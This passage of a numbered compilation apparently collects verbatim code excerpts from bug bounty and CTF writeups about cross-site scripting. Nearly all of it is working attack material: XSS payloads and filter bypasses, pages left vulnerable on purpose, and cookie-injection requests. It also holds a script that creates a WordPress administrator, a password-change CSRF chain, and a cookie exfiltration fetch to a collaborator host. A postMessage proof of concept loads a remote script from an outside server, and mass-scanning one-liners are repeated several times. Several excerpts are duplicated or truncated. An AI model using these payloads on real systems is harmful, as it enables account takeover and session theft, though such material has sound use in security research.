triggering an alert that confirms the XSS vulnerability.
```

## 219. A Tale of OG XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<meta property="og:title" content="<img src=x onerror=alert(document.domain)>" />
<meta property="og:description" content="<img src=x onerror=alert('document.domain')>" />
```

## 220. A Tale of OG XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
   <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>
   <script type="text/javascript">
      alert(document.domain);
   </script>
</svg>
```

## 221. A Tale of OG XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <!-- <title><h1>vulnerable</h1></title> -->
    <title><img src=x onerror=alert("title")></title>
    <meta property="og:title" content="<img src=x onerror=alert(document.domain)>" />
    <meta property="og:type" content="website" />
    <meta property="og:url" content="https://google.com"/>
    <!-- <meta property="og:image" content="https://pmcvariety.files.wordpress.com/2018/01/vin-diesel-bloodshot.jpg?w=1000&h=563&crop=1" /> -->
    <meta property="og:image" content="/evil.svg" />
    <meta property="og:description" content="<img src=x onerror=alert('vulnerable')>" />
</head>
<body>
</body>
</html>
```

## 222. Automating XSS Detection: How My Setup Earned Me a Few Spots in various Hall of Fames
- Source: `telegram writeups (verbatim excerpts)`

```
#!/bin/bash
echo "[+] Running waybackurls"
waybackurls $1 > archive_links
echo "[+] Running gau"
gau $1 >> archive_links
sort -u archive_links -o archive_links
cat archive_links | uro | tee -a archive_links_uro
echo "[+] Starting qsreplace and freq"
cat archive_links_uro | grep "=" | qsreplace '"><img src=x onerror=alert(1)>' | freq | tee -a freq_output | grep -iv "Not Vulnerable" | tee -a freq_xss_findings
echo "[+] Script Execution Ended"
```

## 223. XSS Tipleri için Test Caseler
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>XSS Test Cases</title>
    <style>
        .output {
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <h1>XSS Test Cases</h1>
    <form method="GET">
        <label for="payload">Enter Payload:</label>
        <input type="text" id="payload" name="payload">
        <button type="submit">Submit</button>
    </form>
    <?php
    function sanitizeInput($input) {
        // JavaScript kelimesini ve < > işaretlerini içeren ifadeyi kontrol et
        if (preg_match('/javascript|<|>/', $input)) {
            // Yasaklı karakter kullanıldığında uyarı ver
            echo "Yasaklı karakter kullandınız.";
            return ''; // Güvenli olmayan girişi boş bir string ile değiştir
        }
        return $input;
    }
    if (isset($_GET['payload'])) {
        // Kullanıcı girdisini al ve temizle
        $payload = sanitizeInput($_GET['payload']);
        $decoded_payload = base64_decode($payload);
        // Güvenli hale getirilmiş çıktıyı kullan
        echo "<div class='output'><h2>Output for onload event (iframe)</h2><iframe src='{$payload}'></iframe></div>";
        echo "<div class='output'><h2>Output for onerror event (video)</h2><video src='{$payload}'></video></div>";
        echo "<div class='output'><h2>Output for onbegin event (svg animate)</h2><svg><animate attributeName='{$payload}' /></svg></div>";
        echo "<div class='output'><h2>Output for onfocus event (base64 encoded payload)</h2><input type='text' value='{$decoded_payload}'></div>";
        echo "<div class='output'><h2>Output for ontoggle event (details tag)</h2><details {$payload}>test</details></div>";
        echo "<div class='output'><h2>Output for onclick event (user interaction required)</h2><button value='{$payload}'>Click me</button></div>";
        echo "<div class='output'><h2>Output for oninput event (user interaction required)</h2><input type='text' placeholder='{$decoded_payload}'>";
    }
    ?>
</body>
</html>
```

## 224. XSS Tipleri için Test Caseler
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>XSS Test Cases</title>
</head>
<body>
    <form method="get">
        <label for="input">Input:</label>
        <input type="text" id="input" name="input" />
        <button type="submit">Submit</button>
    </form>
    <?php if (isset($_GET['input'])): ?>
        <?php $input = $_GET['input']; ?>
        <h2>Output 1: object tag with onload event</h2>
        <?php echo '<a href="javascript:'. $input .'">click pls</a>'; ?>
        <h2>Output 2: object tag with javascript protocol</h2>
        <?php echo '<iframe src="data:text/html,'. $input .'"></iframe>'; ?>
        <h2>Output 3: object tag with data protocol</h2>
        <?php echo '<object data="data:text/html,'. base64_decode($input) .'"></object>'; ?>
        <h2>Output 4: iframe tag with data protocol</h2>
        <?php echo '<embed src="data:text/html,'. base64_decode(base64_decode($input)) .'"></embed>'; ?>
        <h2>Output 5: iframe tag with javascript protocol</h2>
        <?php echo '<img src=x onerror="javascript:' . base64_decode($input) . '"></img>'; ?>
        <h2>Output 6: script tag with inline JavaScript</h2>
        <?php echo '<svg onload="javascript:' . base64_decode(base64_decode($input)) . '"></svg>'; 
    <?php endif; ?>
</body>
</html>
```

## 225. XSS Tipleri için Test Caseler
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>XSS Test Cases</title>
</head>
<body>
    <header>
        <h1>XSS Test Cases</h1>
    </header>
    <div>
        <form method="get">
            <label for="input">Input:</label>
            <input type="text" id="input" name="input" />
            <button type="submit">Submit</button>
        </form>
        <?php if (isset($_GET['input'])): ?>
            <?php
            $input = $_GET['input'];
            
            $base64Decoded = base64_decode($input, true);
            $urlDecoded = urldecode($input);
            $htmlDecoded = htmlspecialchars_decode($input);
            $base64HtmlDecoded = htmlspecialchars_decode(base64_decode($input, true));
            $base64UrlDecoded = urldecode(base64_decode($input, true));
            $htmlUrlDecoded = htmlspecialchars_decode(urldecode($input));
            if ($htmlUrlDecoded == $urlDecoded) {
                $htmlUrlDecoded = null ;}
            if ($base64Decoded == $base64UrlDecoded ) {
                $base64UrlDecoded = null ;}
                
            if ($base64Decoded == $base64HtmlDecoded ) {
                $base64HtmlDecoded = null ;}
            if ($urlDecoded == $htmlUrlDecoded ) {
                $htmlUrlDecoded = null ;}
            
            if ($input == $urlDecoded ) {
                $urlDecoded = null ;}
            if ($input == $htmlDecoded ) {
                $htmlDecoded = null ;}
            if ($urlDecoded == $htmlUrlDecoded ) {
                $htmlUrlDecoded = null ;}
            if ($htmlDecoded == $htmlUrlDecoded ) {
                $htmlUrlDecoded = null ;}
            ?>
            <h2>Base64 Encoding</h2>
            <?php echo $base64Decoded; ?>
            <h2>URL Encoding</h2>
            <?php echo $urlDecoded; ?>
            <h2>HTML Encoding</h2>
            <?php echo $htmlDecoded; ?>
            <h2>Base64 + HTML Encoding</h2>
            <?php echo $base64HtmlDecoded; ?>
            <h2>Base64 + URL Encoding</h2>
            <?php echo $base64UrlDecoded; ?>
            <h2>HTML + URL Encoding</h2>
            <?php echo $htmlUrlDecoded; ?>
        <?php endif; ?>
    </div>
</body>
</html>
```

## 226. XSS Tipleri için Test Caseler
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$servername = "localhost";
$username = "db username ismi";
$password = "db şifresi";
$dbname = "db ismi";
// MySQL bağlantısını oluştur
$conn = new mysqli($servername, $username, $password, $dbname);
// Bağlantıyı kontrol et
if ($conn->connect_error) {
    die("Bağlantı hatası: " . $conn->connect_error);
}
// Kullanıcıdan gelen inputu al
if (isset($_GET['input'])) {
    $input = $_GET['input'];
    // Inputu veritabanına kaydet
    $stmt = $conn->prepare("INSERT INTO xss_data (payload) VALUES (?)");
    $stmt->bind_param("s", $input);
    $stmt->execute();
    $stmt->close();
    echo "Input kaydedildi!";
}
$conn->close();
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blind XSS Test</title>
</head>
<body>
    <h1>Blind XSS Test</h1>
    <form method="get">
        <label for="input">Input:</label>
        <input type="text" id="input" name="input" />
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

## 227. XSS Tipleri için Test Caseler
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$servername = "localhost";
$username = "yeni_kullanici";
$password = "gizli_sifre";
$dbname = "blind";
// MySQL bağlantısını oluştur
$conn = new mysqli($servername, $username, $password, $dbname);
// Bağlantıyı kontrol et
if ($conn->connect_error) {
    die("Bağlantı hatası: " . $conn->connect_error);
}
// Veritabanından en son kaydedilen inputu al
$sql = "SELECT payload FROM xss_data ORDER BY id DESC LIMIT 1";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    // Veriyi çek ve ekrana yazdır
    $row = $result->fetch_assoc();
    echo "Son girilen input: " . $row['payload'];
} else {
    echo "Henüz bir input girilmedi.";
}
$conn->close();
?>
```

## 228. Found Multiple Bugs :: XSS, MITM, Sec-MisConf :: In a GOVT Educational Site
- Source: `telegram writeups (verbatim excerpts)`

```
Xss<!--{cke_protected} --!><img src=x onerror=alert(`Professor0xx01`)> -->Attack
Xss<!--{cke{cke_protected}_protected} --!><img src=x onerror=alert(`Professor0xx01`)> Attack
```

## 229. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/2
Host: www.target.com
Cookie: shippingCountry=US; currency=USD; currency=</SCRIPT><SCRIPT>alert()</SCRIPT>;
```

## 230. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
const shippingCountry = searchParams.get('shippingcountry')
const switchCurrency = searchParams.get('switchcurrency')
const currencyRegEx = /^[A-Z]{3}$/
const shippingRegEx = /^[A-Z]{2}$/
if (
  (getCookie(`currency`) &&
    !currencyRegEx.test(getCookie(`currency`))) ||
  (getCookie(`shippingCountry`) &&
    !shippingRegEx.test(getCookie(`shippingCountry`)))
) {
  window.location.href =
    window.location.pathname +
    `?switchcurrency=${window.tenantConfig.application.settings.defaultCurrency}&shippingcountry=${window.tenantConfig.application.settings.defaultCountry}`
}
if (shippingCountry && shippingRegEx.test(shippingCountry)) {
  document.cookie = `shippingCountry=${shippingCountry}; path=/; secure; domain=${rootDomain(
    host
  )}; expires=${oneYearExpire.toUTCString()}`
}
if (switchCurrency && currencyRegEx.test(switchCurrency)) {
  document.cookie = `currency=${switchCurrency}; path=/; secure; domain=${rootDomain(
    host
  )}; expires=${oneYearExpire.toUTCString()}`
}
```

## 231. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/2
Host: www.target.com
Cookie: shippingCountry=AB; currency=ABC; currency=</SCRIPT><SCRIPT>alert()</SCRIPT>;
```

## 232. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/2
Host: www.target.com
Cookie: shippingCountry=AB; currency=ABC; shippingCountry=US; currency=USD;
        AUTH_TOKEN=TOKEN;
```

## 233. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/2
Host: www.target.com
Cookie: shippingCountry=AB; currency=ABC; shippingCountry=US; currency=USD;
        AUTH_TOKEN=TOKEN; currency=</SCRIPT><SCRIPT>alert(SECOND XSS)</SCRIPT>;
```

## 234. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
function setCookie(name, value, days) {
    if (document.cookie.includes('currency=USD')) {
        const expires = new Date();
        expires.setTime(expires.getTime() + (days * 24 * 60 * 60 * 1000));
        document.cookie = `${name}=${value};expires=${expires.toUTCString()};path=/`;
        console.log(document.cookie)
    }
}
setInterval(() => {
    setCookie('currency', `</SCRIPT><SCRIPT>alert('SECOND XSS')</SCRIPT>`, 366);
}, 1);
```

## 235. **Turning a “Useless” Self-XSS into a Full PII Leak Through Bug Chaining**
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/2
Host: www.target.com
Cookie: shippingCountry=AB; currency=ABC; shippingCountry=US; currency=USD;
        AUTH_TOKEN=TOKEN; currency=</SCRIPT><SCRIPT>alert(SECOND XSS)</SCRIPT>;
```

## 236. The Ultimate Guide to Finding and Escalating XSS Bugs
- Source: `telegram writeups (verbatim excerpts)`

```
var req = new XMLHttpRequest();
var url = "/changepassword.php";
var regex = /token" value="([^"]*?)"/g;
req.open("GET", url, false);
req.send();
var nonce = regex.exec(req.responseText);
var nonce = nonce[1];
var params = "action=changepassword&csrf_token="+nonce+"&new_password=pwn3d";
req.open("POST", url, true);
req.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
req.send(params);
```

## 237. The Ultimate Guide to Finding and Escalating XSS Bugs
- Source: `telegram writeups (verbatim excerpts)`

```
var wp_root = "http://example.com" // don't add a trailing slash
var req = new XMLHttpRequest();
var url = wp_root + "/wp-admin/user-new.php";
var regex = /ser" value="([^"]*?)"/g;
req.open("GET", url, false);
req.send();
var nonce = regex.exec(req.responseText);
var nonce = nonce[1];
var params = "action=createuser&_wpnonce_create-user="+nonce+"&user_login=hacker&email=hacker@example.com&pass1=AttackerP455&pass2=AttackerP455&role=administrator";
req.open("POST", url, true);
req.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
req.send(params);
```

## 238. The Ultimate Guide to Finding and Escalating XSS Bugs
- Source: `telegram writeups (verbatim excerpts)`

```
window.history.replaceState(null, '', "<script>alert(1)</script>");
window.location.replace('http://localhost:8000/');
```

## 239. HackTrick: Stored XSS via a SVG image
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<head>
  <title>Example of stored XSS with SVG file </title>
</head>
<body>
<script type="text/javascript">
// Function to set a cookie
function setCookie(cookieName, cookieValue, expirationDays) {
  var date = new Date();
  date.setTime(date.getTime() + (expirationDays * 24 * 60 * 60 * 1000));
  var expires = 'expires=' + date.toUTCString();
  document.cookie = cookieName + '=' + encodeURIComponent(cookieValue) + '; ' + expires + '; path=/';
}
// create a cookie for this page
setCookie('username', 'JohnDoe', 7); // Sets a cookie named 'username' with value 'JohnDoe' that expires in 7 days
</script>
 <svg width="100" height="100" xmlns="http://www.w3.org/2000/svg">
    <circle cx="50" cy="50" r="40" stroke="black" stroke-width="3" fill="red" />
  <script type="text/javascript">
    <![CDATA[
      // JavaScript code embedded in the SVG
      function getUserCookies() {
  
        // Read all cookies
        var allCookies = document.cookie;
        alert("Cookies found:" + allCookies)
      }
      // call the function
      getUserCookies();
    ]]>
  </script>
  </svg>
</body>
</html>
```

## 240. How I Turned a Language Parameter Into DOM-Based XSS Across Multiple Affiliate Portals
- Source: `telegram writeups (verbatim excerpts)`

```
<a langid="1">
  <img src=x onerror=alert(document.domain)>
  ">Language
</a>
```

## 241. How I Turned a Language Parameter Into DOM-Based XSS Across Multiple Affiliate Portals
- Source: `telegram writeups (verbatim excerpts)`

```
JavaScript executes in the origin
         |
         v
Browser sends eligible authenticated requests
         |
         v
Server processes requests according to permissions
```

## 242. Cross-Site-Scripting (XSS): Understanding and Mitigating Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
1 <script>alert('XSS')</script>
2 <img src=x onerror=alert('XSS')>
3 <svg/onload=alert('XSS')>
```

## 243. Cross-Site-Scripting (XSS): Understanding and Mitigating Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
1 <script>alert('XSS')</script>
2 <img src=x onerror=alert('XSS')>
3 <svg/onload=alert('XSS')>
```

## 244. Cross-Site-Scripting (XSS): Understanding and Mitigating Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
1 <script>alert('XSS')</script>
2 <img src=x onerror=alert('XSS')>
3 <svg/onload=alert('XSS')>
```

## 245. Cross-Site-Scripting (XSS): Understanding and Mitigating Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
1 <script>alert('XSS')</script>
2 <img src=x onerror=alert('XSS')>
3 <svg/onload=alert('XSS')>
```

## 246. Cross-Site-Scripting (XSS): Understanding and Mitigating Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- vulnerable_page.html -->
<script>
var data = document.location.hash.substring(1);
document.write("Welcome, " + data);
</script>
```

## 247. Cross-Site-Scripting (XSS): Understanding and Mitigating Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- vulnerable_form.html -->
<form onsubmit="displayMessage(); return false;">
    <input type="text" id="message" placeholder="Enter your message…">
    <input type="submit" value="Submit">
</form>
<div id="output"></div>
<script>
function displayMessage() {
    var message = document.getElementById("message").value;
    document.getElementById("output").innerHTML = "Your message: " + message;
}
</script>
```

## 248. **Cross-Site Scripting (XSS): Techniques, Bypasses, and Detection**
- Source: `telegram writeups (verbatim excerpts)`

```
<input value="rootast" onmouseover="alert(1)" > 
// paylaod -> " onmouseover="alert(1)
```

## 249. **Cross-Site Scripting (XSS): Techniques, Bypasses, and Detection**
- Source: `telegram writeups (verbatim excerpts)`

```
btoa("alert(1)");  // Encodes to Base64
atob("YWxlcnQoMSk=");  // Decodes Base64 back to "alert(1)"
```

## 250. **Cross-Site Scripting (XSS): Techniques, Bypasses, and Detection**
- Source: `telegram writeups (verbatim excerpts)`

```
\\141\\154\\145\\162\\164(1);  // Octal for "alert(1)"
\\x61\\x6c\\x65\\x72\\x74(1);  // Hex for "alert(1)"
```

## 251. **Cross-Site Scripting (XSS): Techniques, Bypasses, and Detection**
- Source: `telegram writeups (verbatim excerpts)`

```
var a = "al";
var b = "ert(1)";
a.concat(b);  // Outputs "alert(1)"
```

## 252. **Cross-Site Scripting (XSS): Techniques, Bypasses, and Detection**
- Source: `telegram writeups (verbatim excerpts)`

```
// Blocked: eval("alert(1)");
// Alternative:
setTimeout(”\\x61\\u{65}\\162t(2)”)
setInterval(”\\x61\\u{65}\\162t(2)”)
Function("alert(2)")``
Function("alert(2)")()
(Function("alert(2)"))()
Function("alert(1)")();  // Avoids using eval()
```

## 253. **Cross-Site Scripting (XSS): Techniques, Bypasses, and Detection**
- Source: `telegram writeups (verbatim excerpts)`

```
<iframe src="data:text/html, <svg onload=alert(2)>">
<iframe/src="data:text/html;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+"></iframe> // output -> alert2()
```

## 254. Weaponizing XSS for Maximum Impact
- Source: `telegram writeups (verbatim excerpts)`

```
GET /products?url=javascript:import(%22https://cdn.jsdelivr.net/gh/itsryuku/jsdlvr/poc.js%22)&label=BUGCROWD%20POC!%20CLICK%20FOR%2050%25%20OFF%20EVERYTHING!! HTTP/1.1
Host: redacted.com
```

## 255. Weaponizing XSS for Maximum Impact
- Source: `telegram writeups (verbatim excerpts)`

```
window[_0x15ee85(447)](
    "message",
    function (_0x678474) {
        var _0x35134a = _0x15ee85;
        try {
            if (void 0 === _0x678474[_0x35134a(444)]) return;
            if (null === _0x678474[_0x35134a(444)]) return;
            if (void 0 === _0x678474[_0x35134a(444)][_0x35134a(231)]) return;
            if (void 0 === _0x678474[_0x35134a(444)][_0x35134a(649)]) return;
            if (_0x678474[_0x35134a(444)][_0x35134a(231)] !== _0x35134a(251))
                return;
            eval(_0x678474[_0x35134a(444)][_0x35134a(649)]);
        } catch (a) {}
    },
    !1
);
```

## 256. Weaponizing XSS for Maximum Impact
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <button id="target">PoC</button>
    <script>
        document
            .querySelector("#target")
            .addEventListener("click", function () {
                // Open the vulnerable page
                const win = window.open("https://redacted.com/");
                
                // Define the malicious message that will trigger the XSS
                // This code injects an external script that handles session theft
                const payload = {
                    eval: "s=document.createElement('script');s.src='https://myserver.com/poc.js';document.body.appendChild(s)",
                    target: "framework",
                };
                // Send the message once loaded
                setTimeout(() => win.postMessage(payload, "*"), 4000);
            });
    </script>
</body>
```

## 257. Challenge: Multi-Stage Attack Chain Leading to Flag Disclosure
- Source: `telegram writeups (verbatim excerpts)`

```
@app.route('/post/new', methods=['GET', 'POST'])
@login_required
def post_new():
    if request.method == 'POST':
        title = request.form.get('title', '').strip()
        content = request.form.get('content', '').strip()
        
        if not title or not content:
            flash('Title and content required.', 'error')
            return render_template('post_new.html')
        
        post = Post(
            title=title,
            content=content,
            author_id=session['user_id']
        )
        db.session.add(post)
        db.session.commit()
        
        flash('Post created!', 'success')
        return redirect(url_for('post_view', post_id=post.id))
    
    return render_template('post_new.html')
```

## 258. Challenge: Multi-Stage Attack Chain Leading to Flag Disclosure
- Source: `telegram writeups (verbatim excerpts)`

```
@app.route('/api/jsonp')
def api_jsonp():
    callback = request.args.get('callback', 'handleData')
    
    if '<' in callback or '>' in callback:
        callback = 'handleData'
    
    user_data = {
        'authenticated': 'user_id' in session,
        'timestamp': time.time()
    }
    
    if 'user_id' in session:
        user = User.query.get(session['user_id'])
        if user:
            user_data['username'] = user.username
    
    response = f"{callback}({json.dumps(user_data)})"
    return Response(response, mimetype='application/javascript')
```

## 259. XSS’e Gerçekçi Bir Yaklaşım
- Source: `telegram writeups (verbatim excerpts)`

```
<div class="yorum">
  <p><script>alert('XSS Saldırısı!');</script></p>
</div>
```

## 260. **“XSS ve Context Örnekleri”**
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
   var data = "<?php echo $_GET['data']; ?>";
   alert(data);
</scrip
```

## 261. **“XSS ve Context Örnekleri”**
- Source: `telegram writeups (verbatim excerpts)`

```
<div style="background-image: url('javascript:alert(1)')">
   Malicious Style
</div>
```

## 262. **“XSS ve Context Örnekleri”**
- Source: `telegram writeups (verbatim excerpts)`

```
const userData = JSON.parse('{"user": "<script>alert(1)</script>"}');
document.getElementById("output").innerHTML = userData.user;
```

## 263. This is a bug that I found on a private program.
- Source: `telegram writeups (verbatim excerpts)`

```
function getCookie(name) {
  const value = `; ${document.cookie}`;
  const parts = value.split(`; ${name}=`);
  if (parts.length === 2) return parts.pop().split(';').shift();
}
let csrfToken = getCookie("TOKEN")
let ws = new WebSocket("wss://example.com?token="+csrfToken);
ws.onmessage = function(e) {
 // send to attacker-controlled server
 alert(e.data)
}
```

## 264. Hi guys, in this writeup I will be showing you how I was able to get a reflected XSS on a VueJS application.
- Source: `telegram writeups (verbatim excerpts)`

```
{{_Vue.h.constructor`alert(1)`()}}
{{$emit.constructor`alert(1)`()}}
```

## 265. Hi guys, in this writeup I will be showing you how I was able to get a reflected XSS on a VueJS application.
- Source: `telegram writeups (verbatim excerpts)`

```
{{_Vue.h.constructor('x','console.log("HI this is sid0krypt")')(this)}}
{{_Vue.h.constructor('x','console.log(x)')(this)}}
```

## 266. Hi guys, in this writeup I will be showing you how I was able to get a reflected XSS on a VueJS application.
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('https://{collaborator link}', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
  });
```

## 267. Hi guys, in this writeup I will be showing you how I was able to get a reflected XSS on a VueJS application.
- Source: `telegram writeups (verbatim excerpts)`

```
{{$emit.constructor`history.replaceState(null, null, '../../../login');
document.body.innerHTML = "</br></br></br></br></br><h1>Please login to continue and this is a POC by sid0krypt😌💕</h1><form>Username: <input type='text'>Password: <input type='password'></form><input value='submit' type='submit'>"`()}}
```

## 268. Understanding Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
from flask import Flask, request, render_template_string
app = Flask(__name__)
comments = [
    "Good article!",
    "Very informative.",
    "Nice work!"
]
@app.route('/')
def index():
    comments_html = "".join(f"<p>{comment}</p>" for comment in comments)
    return render_template_string(open('index.html').read().replace("<!-- Comments will be displayed here -->", comments_html))
@app.route('/submit-comment', methods=['POST'])
def submit_comment():
    comment = request.form['comment']
    comments.append(comment)
    return index()
if __name__ == '__main__':
    app.run(debug=True)
```

## 269. Understanding Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
from markupsafe import escape
@app.route('/')
def index():
    comments_html = "".join(f"<p>{escape(comment)}</p>" for comment in comments)
    return render_template_string(open('index.html').read().replace("<!-- Comments will be displayed here -->", comments_html))
@app.route('/submit-comment', methods=['POST'])
def submit_comment():
    comment = escape(request.form['comment'])
    comments.append(comment)
    return index()
```

## 270. Understanding `window.postMessage()` and Its XSS Risks
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- index.html -->
<html>
<head>
  <title>XSS_ME_</title>
</head>
<script>
  window.addEventListener('message', function(e) {
    // Vulnerability: No origin validation, blindly trusting received data
    document.getElementById('s').innerHTML = e.data.s;
  });
</script>
<form>
  <h3 id="s">Postmessage XSS</h3>           
  <input type="text"></input>                            
  <input type="button" value="Click">
</form>
</body>
</html>
```

## 271. Understanding `window.postMessage()` and Its XSS Risks
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- exploit.html -->
<html>
<body>
  <input type="button" value="Click Me" id="btn">
</body>
<script>
  document.getElementById('btn').onclick = function(e) {  
    // Open the vulnerable page in a new window
    window.poc = window.open('http://spidey.com/index.html');
    
    // Send a malicious message after a short delay
    setTimeout(function() {       
      window.poc.postMessage({
        "s": "<img src='x' onerror='alert(1);'>"
      }, '*'); // '*' wildcard allows sending the message to any domain
    }, 2000);
  }
</script>
</html>
```

## 272. This is my third bug bounty report: How I found an XSS vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>CSRF TO XSS</title>
</head>
<body>
    <form id="autoForm" action="evil.com/evil.php" method="POST">
        <input type="hidden" id="passwordField" name="password" value=""> </form>
    <script>
        const e = '<script>alert(document.cookie)<\/script>'; document.getElementById("passwordField").value = e; document.getElementById("autoForm").submit();
    </script>
</body>
</html>
```

## 273. Automate XSS using Dalfox, WaybackURL, GF Patterns($$$).
- Source: `telegram writeups (verbatim excerpts)`

```
- Use Waybackurls by Tomnomnom to Fetch URLS for Specific Target.
- Use qsreplace for Accept URLs on stdin, replace all query string values with a user-supplied value, only output each combination of query string parameters once per host and path.* Steps :
waybackurls testphp.vulnweb.com| grep ‘=’ | qsreplace ‘“><script>alert(1)</script>’ | while read host do ; do curl -s — path-as-is — insecure “$host” | grep -qs “<script>alert(1)</script>” && echo “$host \033[0;31m” Vulnerable;done
```

## 274. Automate XSS using Dalfox, WaybackURL, GF Patterns($$$).
- Source: `telegram writeups (verbatim excerpts)`

```
echo “test.url” | waybackurls | grep “=” | tee waybackurls.txt
cat waybackruls | egrep -iv “.(jpg|jpeg|js|css|gif|tif|tiff|png|woff|woff2|ico|pdf|svg|txt)” | qsreplace ‘“><()’| tee combinedfuzz.json && cat combinedfuzz.json | while read host do ; do curl — silent — path-as-is — insecure “$host” | grep -qs “\”><()” && echo -e “$host \033[91m Vullnerable \e[0m \n” || echo -e “$host \033[92m Not Vulnerable \e[0m \n”; done | tee XSS.txt
```

## 275. XSS Tools
- Source: `telegram writeups (verbatim excerpts)`

```
waybackurls testphp.vulnweb.com| grep ‘=’ | qsreplace ‘“><script>alert(1)</script>’ | while read host do ; do curl -s — path-as-is — insecure “$host” | grep -qs “<script>alert(1)</script>” && echo “$host \033[0;31m” Vulnerable;done
```

## 276. XSS Tools
- Source: `telegram writeups (verbatim excerpts)`

```
echo “test.url” | waybackurls | grep “=” | tee waybackurls.txt
cat waybackruls | egrep -iv “.(jpg|jpeg|js|css|gif|tif|tiff|png|woff|woff2|ico|pdf|svg|txt)” | qsreplace ‘“><()’| tee combinedfuzz.json && cat combinedfuzz.json | while read host do ; do curl — silent — path-as-is — insecure “$host” | grep -qs “\”><()” && echo -e “$host \033[91m Vullnerable \e[0m \n” || echo -e “$host \033[92m Not Vulnerable \e[0m \n”; done | tee XSS.txt
```

## 277. Your First 5,000$ XSS
- Source: `telegram writeups (verbatim excerpts)`

```
waybackurls testphp.vulnweb.com| grep ‘=’ | qsreplace ‘“><script>alert(1)</script>’ | while read host do ; do curl -s — path-as-is — insecure “$host” | grep -qs “<script>alert(1)</script>” && echo “$host \033[0;31m” Vulnerable;done
```

## 278. Your First 5,000$ XSS
- Source: `telegram writeups (verbatim excerpts)`

```
echo “test.url” | waybackurls | grep “=” | tee waybackurls.txt
cat waybackruls | egrep -iv “.(jpg|jpeg|js|css|gif|tif|tiff|png|woff|woff2|ico|pdf|svg|txt)” | qsreplace ‘“><()’| tee combinedfuzz.json && cat combinedfuzz.json | while read host do ; do curl — silent — path-as-is — insecure “$host” | grep -qs “\”><()” && echo -e “$host \033[91m Vullnerable \e[0m \n” || echo -e “$host \033[92m Not Vulnerable \e[0m \n”; done | tee XSS.txt
```

## 279. Your First 5,000$ XSS
- Source: `telegram writeups (verbatim excerpts)`

```
waybackurls testphp.vulnweb.com| grep ‘=’ | qsreplace ‘“><script>alert(1)</script>’ | while read host do ; do curl -s — path-as-is — insecure “$host” | grep -qs “<script>alert(1)</script>” && echo “$host \033[0;31m” Vulnerable;done
```

## 280. Your First 5,000$ XSS
- Source: `telegram writeups (verbatim excerpts)`

```
echo “test.url” | waybackurls | grep “=” | tee waybackurls.txt
cat waybackruls | egrep -iv “.(jpg|jpeg|js|css|gif|tif|tiff|png|woff|woff2|ico|pdf|svg|txt)” | qsreplace ‘“><()’| tee combinedfuzz.json && cat combinedfuzz.json | while read host do ; do curl — silent — path-as-is — insecure “$host” | grep -qs “\”><()” && echo -e “$host \033[91m Vullnerable \e[0m \n” || echo -e “$host \033[92m Not Vulnerable \e[0m \n”; done | tee XSS.txt
```

## 281. Intigriti XSS Challenge: Beyond the Sanitizer
- Source: `telegram writeups (verbatim excerpts)`

```
<div id="archive-latch" data-key="river-lantern">
  <a id="record-anchor"
     data-index="/echo.php?channel=echo&listener=alert(document.domain)//">
    signal
  </a>
</div>
```

## 282. XSS on out of scope domain? CORS is your secret weapon!
